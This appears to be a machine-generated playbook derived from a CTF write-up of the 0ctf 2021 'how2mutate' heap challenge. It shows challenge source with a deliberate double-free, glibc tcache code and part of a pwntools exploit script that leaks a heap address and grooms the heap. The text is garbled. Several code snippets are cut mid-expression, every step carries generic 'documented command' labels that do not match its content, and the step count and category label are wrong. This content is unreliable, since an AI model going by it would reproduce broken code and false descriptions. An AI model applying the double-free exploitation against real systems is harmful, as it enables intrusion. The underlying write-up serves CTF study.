# how2mutate

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-8DAD319074AEF019`
> Repository: perfectblue/ctf-writeups
> Original path: 2021/0ctf-2021-quals/how2mutate/README.md
> Source: https://github.com/perfectblue/ctf-writeups/blob/db9b964bf35c210567ea508383e91a9c423adaee/2021/0ctf-2021-quals/how2mutate/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** 2021
**Difficulty:** 

## Description

Public 2021 write-up for how2mutate.

## Concept

Reproduce the documented solution for how2mutate and recover the flag.

## Objective

Reproduce the documented solution for how2mutate and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```cpp
void add_seed() {
    int i=0;
    while (i0 && sz<0x8000) {
            printf("content: ");
            seeds[i] = util_Calloc(sz);
            read(0, seeds[i], seedssz[i]);
        }
    }
}
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```cpp
void mutate_seed() {
    char buf[16];
    printf("index: ");
    read(0, buf, 4);
    if (buf[0]>='0' && buf[0]size = seedssz[idx];
            memcpy(run.dynfile->data, seeds[idx], seedssz[idx]);
            mangle_mangleContent(&run, 1);
            seedssz[idx] = run.dynfile->size;
            seeds[idx] = util_Realloc(seeds[idx], seedssz[idx]);
            memcpy(seeds[idx], run.dynfile->data, seedssz[idx]);
        }
    }
}
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```cpp
// @ libhfcommon/util.c

void* util_Realloc(void* ptr, size_t sz) {
    void* ret = realloc(ptr, sz); // < free once if size is zero
    if (ret == NULL) {
        PLOG_W("realloc(%p, %zu)", ptr, sz); // free leak :D
        free(ptr); // < free second time if realloc returned null
        return NULL;
    }
    return ret;
}
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```cpp
if (__glibc_unlikely (e->key == tcache))
      {
        tcache_entry *tmp;
        size_t cnt = 0;
        LIBC_PROBE (memory_tcache_double_free, 2, e, tc_idx);
        for (tmp = tcache->entries[tc_idx];
         tmp;
         tmp = REVEAL_PTR (tmp->next), ++cnt)
          {
        if (tmp == e)
          malloc_printerr ("free(): double free detected in tcache 2");
        /* If we get here, it was a coincidence.  We've wasted a
           few cycles, but don't abort.  */
          }
      }

    if (tcache->counts[tc_idx] < mp_.tcache_count) // < this is performed after tcache key checks :(
      {
        tcache_put (p, tc_idx);
        return;
      }
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```cpp
int fuzzone(char* buf) {
    //
    if (buf[0] == '0') {
        bool ok=true;
        for (i=2; i<15; i++) {
            buf[i] -= buf[i-1];
            if (buf[i] != buf[i+1])
                ok = false;
        }
        if (ok)
            puts("path 9");
    }
    return 0;
```

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

```py
MODE=DONT_WAIT

set_mutate(0)

for i in range(6):
    delete_seed(i)

add_seed("")
mutate_seed(0)

r.recvuntil("realloc(")
tmp = r.recvuntil(",")[2:-1]
print tmp
if len(tmp) % 2:
    tmp += "0"

heap = u64(binascii.unhexlify(tmp)[::-1].ljust(8,"\x00"))
log.info("heap @ " +hex(heap))

#MODE = DONT_WAIT

for i in range(4):
    add_seed("T" * 8)

add_seed("X" * (0xe0 + 0x20 + offset)) # padding
add_seed("A"*8) # fd = "0"

add_seed("") # victim @ 6

for i in range(4):
    delete_seed(i)

delete_seed(5) # delete prev chunk
```

## Source

- Repository: `perfectblue/ctf-writeups`
- Path: `2021/0ctf-2021-quals/how2mutate/README.md`
- Commit: `db9b964bf35c210567ea508383e91a9c423adaee`
- URL: https://github.com/perfectblue/ctf-writeups/blob/db9b964bf35c210567ea508383e91a9c423adaee/2021/0ctf-2021-quals/how2mutate/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
